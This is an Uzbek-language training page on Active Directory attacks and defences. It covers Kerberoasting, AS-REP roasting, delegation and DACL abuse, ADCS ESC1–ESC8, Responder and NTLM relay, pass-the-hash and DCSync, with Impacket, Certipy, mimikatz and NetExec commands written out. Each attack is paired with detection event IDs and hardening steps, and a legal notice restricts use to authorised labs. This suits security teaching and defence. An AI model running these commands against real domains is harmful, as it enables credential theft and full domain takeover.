# Senior++ · Active Directory — hujum va himoya (advanced)

> **Qisqacha:** AD — korxona tarmoqlarining markazi va red team’ning asosiy maydoni. Bu yerda advanced zanjir: enumeration → kredentsial → Kerberos hujumlari (Kerberoasting, AS-REP, delegation) → DACL abuse → ADCS (ESC1-8) → lateral movement (PtH/PtT) → DCSync/Golden Ticket → trust. Har biriga **detection** va **himoya**. Faqat GOAD/o‘z lab yoki yozma ruxsat.
>
> To‘liq tafsilot pastda. Qonuniy eslatma tagida.

---

## 0. AD asoslari (tez takror)
- **Domain / Forest / OU / GPO** — tuzilma va siyosat.
- **Kerberos** — autentifikatsiya (TGT/TGS, KDC = DC).
- **LDAP** — katalog so‘rovlari.
- **SID, RID, SPN** — identifikatorlar.
- **NTLM** — eski, lekin hali ishlaydigan autentifikatsiya (hash-based).

## 1. Enumeration (BloodHound markazda)
```bash
# Ma'lumot yig‘ish (ruxsatli domen akkaunt bilan)
bloodhound-python -u user -p pass -d corp.local -c all -ns <DC_IP>
# yoki SharpHound.exe -c All
```
BloodHound grafikada **eng qisqa hujum yo‘lini** (shortest path to Domain Admin) ko‘rsatadi — DACL, guruh, sessiya, delegation bo‘yicha.

```bash
# NetExec (sobiq CrackMapExec) — ommaviy enum/audit
nxc smb <subnet> -u user -p pass           # SMB enum
nxc smb <DC> -u user -p pass --users       # domen foydalanuvchilar
nxc ldap <DC> -u user -p pass --bloodhound # LDAP’dan BH
```

## 2. Kerberos hujumlari (AD’ning yuragi)

### 2.1 Kerberoasting
SPN’ga ega service akkauntlarning TGS’ini so‘rab, offline parol buzish (parol zaif bo‘lsa).
```bash
# Impacket
GetUserSPNs.py corp.local/user:pass -dc-ip <DC> -request
# → $krb5tgs$... hash → hashcat -m 13100
```
**Detection:** Event 4769 (TGS so‘rovi) RC4 (etype 0x17) bilan, bitta akkauntdan ko‘p SPN so‘rovi. **Himoya:** uzun (25+) parol service akkauntga, gMSA (avtomatik parol), AES majburiy.

### 2.2 AS-REP Roasting
Pre-auth o‘chirilgan akkauntlar uchun AS-REP’ni so‘rab offline buzish.
```bash
GetNPUsers.py corp.local/ -usersfile users.txt -dc-ip <DC>
# hashcat -m 18200
```
**Himoya:** "Do not require Kerberos preauthentication"ni o‘chirish.

### 2.3 Delegation (advanced)
| Tur | Xavf |
|---|---|
| **Unconstrained** | DC’ga delegatsiya qilingan host TGT’larni ushlaydi → DA |
| **Constrained (S4U)** | Belgilangan xizmatga impersonatsiya |
| **Resource-Based (RBCD)** | Ob'ekt DACL orqali impersonatsiya — ko‘p ishlatiladi |

```bash
# RBCD misoli (Impacket)
# ob'ektda GenericWrite bo‘lsa: msDS-AllowedToActOnBehalfOfOtherIdentity o‘rnatiladi
rbcd.py -delegate-to 'TARGET$' -from 'ATTACKER$' -action write corp.local/user:pass
getST.py -spn cifs/target corp.local/attacker$ -impersonate Administrator
```
**Detection:** `msDS-AllowedToActOnBehalfOf...` o‘zgarishi (Event 5136), S4U2Proxy anomaliya. **Himoya:** delegatsiyani cheklash, "sensitive, cannot be delegated" bayrog‘i, Protected Users guruhi.

## 3. DACL / ACL abuse
Ob'ektlar ustidagi huquqlar (GenericAll, GenericWrite, WriteDACL, ForceChangePassword) zanjiri → privesc.
```
# BloodHound bu zanjirlarni avtomatik ko‘rsatadi:
# User → GenericWrite → Group → GenericAll → User → DCSync
```
**Detection:** DACL o‘zgarishlari (Event 4662, 5136). **Himoya:** ACL audit (BloodHound/PingCastle), tiering.

## 4. ADCS — sertifikat hujumlari (ESC1-ESC8)
AD Certificate Services noto‘g‘ri sozlansa → domain takeover. Eng zamonaviy va kuchli yo‘l.
```bash
certipy find -u user@corp.local -p pass -dc-ip <DC> -vulnerable
# ESC1: shablon "enrollee supplies subject" + client auth → istalgan user sertifikati
certipy req -u user -p pass -ca CA -template VulnTemplate -upn administrator@corp.local
certipy auth -pfx administrator.pfx     # TGT/hash → DA
```
| ESC | Muammo |
|---|---|
| ESC1 | Enrollee SAN belgilaydi |
| ESC2/3 | Any Purpose / Enrollment Agent |
| ESC4 | Shablon DACL zaif |
| ESC6 | CA EDITF_ATTRIBUTESUBJECTALTNAME2 |
| ESC8 | NTLM relay → web enrollment |

**Detection:** Event 4886/4887 (sertifikat so‘rov/berish), anomal SAN. **Himoya:** shablonlarni audit, manager approval, `certipy`/PingCastle bilan tekshirish.

## 5. Kredentsial yig‘ish va NTLM relay

### Responder (LLMNR/NBT-NS poisoning)
Tarmoqda noto‘g‘ri nom so‘rovlariga javob berib, NTLMv2 hash tutadi.
```bash
responder -I eth0
# tutilgan hash → hashcat -m 5600
```
### NTLM relay (ntlmrelayx)
Tutilgan autentifikatsiyani boshqa xizmatga uzatish (SMB signing o‘chiq bo‘lsa).
```bash
ntlmrelayx.py -tf targets.txt -smb2support
```
**Detection:** LLMNR/NBT-NS trafigi, bir hostdan ko‘p autentifikatsiya. **Himoya:** LLMNR/NBT-NS **o‘chirish**, SMB signing **majburiy**, EDR.

## 6. Lateral movement (hashdan foydalanish)
| Texnika | Nima |
|---|---|
| **Pass-the-Hash (PtH)** | NTLM hash bilan autentifikatsiya (parolsiz) |
| **Pass-the-Ticket (PtT)** | Kerberos ticket bilan |
| **Overpass-the-Hash** | Hash → TGT |
```bash
# Impacket (ruxsatli test)
psexec.py -hashes :<NTLM> corp.local/admin@target
wmiexec.py corp.local/admin@target -hashes :<NTLM>
evil-winrm -i target -u admin -H <NTLM>
```
**Detection:** Event 4624 Type 3 + NTLM, anomal admin sessiyalar, "impossible travel". **Himoya:** LAPS (lokal admin parol), credential guard, tiering, Protected Users.

## 7. Domain dominance (eng yuqori)
### DCSync
DC huquqi (Replicating Directory Changes) bo‘lsa — istalgan parol hashini "replikatsiya" bilan olish.
```bash
secretsdump.py -just-dc corp.local/admin@DC -hashes :<NTLM>
# yoki mimikatz: lsadump::dcsync /user:krbtgt
```
### Golden / Silver Ticket
`krbtgt` hashi bilan **Golden Ticket** — istalgan foydalanuvchi sifatida cheksiz TGT. Silver — service hash bilan bitta xizmatga.
```
# Golden ticket uchun krbtgt NTLM + domain SID kerak (DA bo‘lgach)
```
**Detection:** DCSync (Event 4662 replication GUID, DC bo‘lmagan hostdan), anomal TGT (umr muddati, krbtgt). **Himoya:** krbtgt parolini 2 marta rotatsiya, DA’ni cheklash, monitoring.

## 8. Trust va forest (eng advanced)
Domain/forest trust orqali bir domendan boshqasiga o‘tish (SID history, inter-realm TGT). **Himoya:** SID filtering, selective authentication, trust audit.

## 9. 🛡️ BLUE TEAM — AD detection stacki
- **Loglar**: 4624/4625 (logon), 4768/4769 (Kerberos), 4662/5136 (ob'ekt o‘zgarishi), 4886/4887 (ADCS).
- **Tool**: Microsoft Defender for Identity (ATA vorisi), PingCastle, BloodHound (o‘zingga qarshi), Purple Knight.
- **Honeytokens**: soxta SPN/akkaunt — Kerberoasting’ni ushlaydi.
- **Himoya asoslari**: tiering (Tier 0/1/2), LAPS, gMSA, SMB signing, LLMNR off, Protected Users, krbtgt rotatsiya, kuchli service parollar, ADCS audit.

## 10. Amaliy lab: GOAD
**GOAD** (Game of Active Directory — https://github.com/Orange-Cyberdefense/GOAD) — to‘liq zaif AD laboratoriya. Yuqoridagi barcha hujumni bosqichma-bosqich o‘rgatadi. Har hujumdan keyin: "buni qaysi log/qoida bilan ushlayman?" deb yozing.

---

---

## ⚖️ Qonuniy eslatma

Bu sahifadagi tool va texnikalar **faqat o‘zingizga tegishli yoki egasidan yozma ruxsat (Rules of Engagement) olingan** tizimlarda qo‘llanadi. Ruxsatsiz skanerlash, parol sinash, kirish yoki ma’lumot o‘g‘irlash — O‘zbekiston Jinoyat Kodeksi (272–278-moddalar) va xalqaro qonunlar bo‘yicha **jinoiy javobgarlik**. Professional pentest doim **scope hujjati + yozma ruxsat** bilan boshlanadi. Mashq uchun: o‘z VM laboratoriyangiz, TryHackMe, Hack The Box, VulnHub.
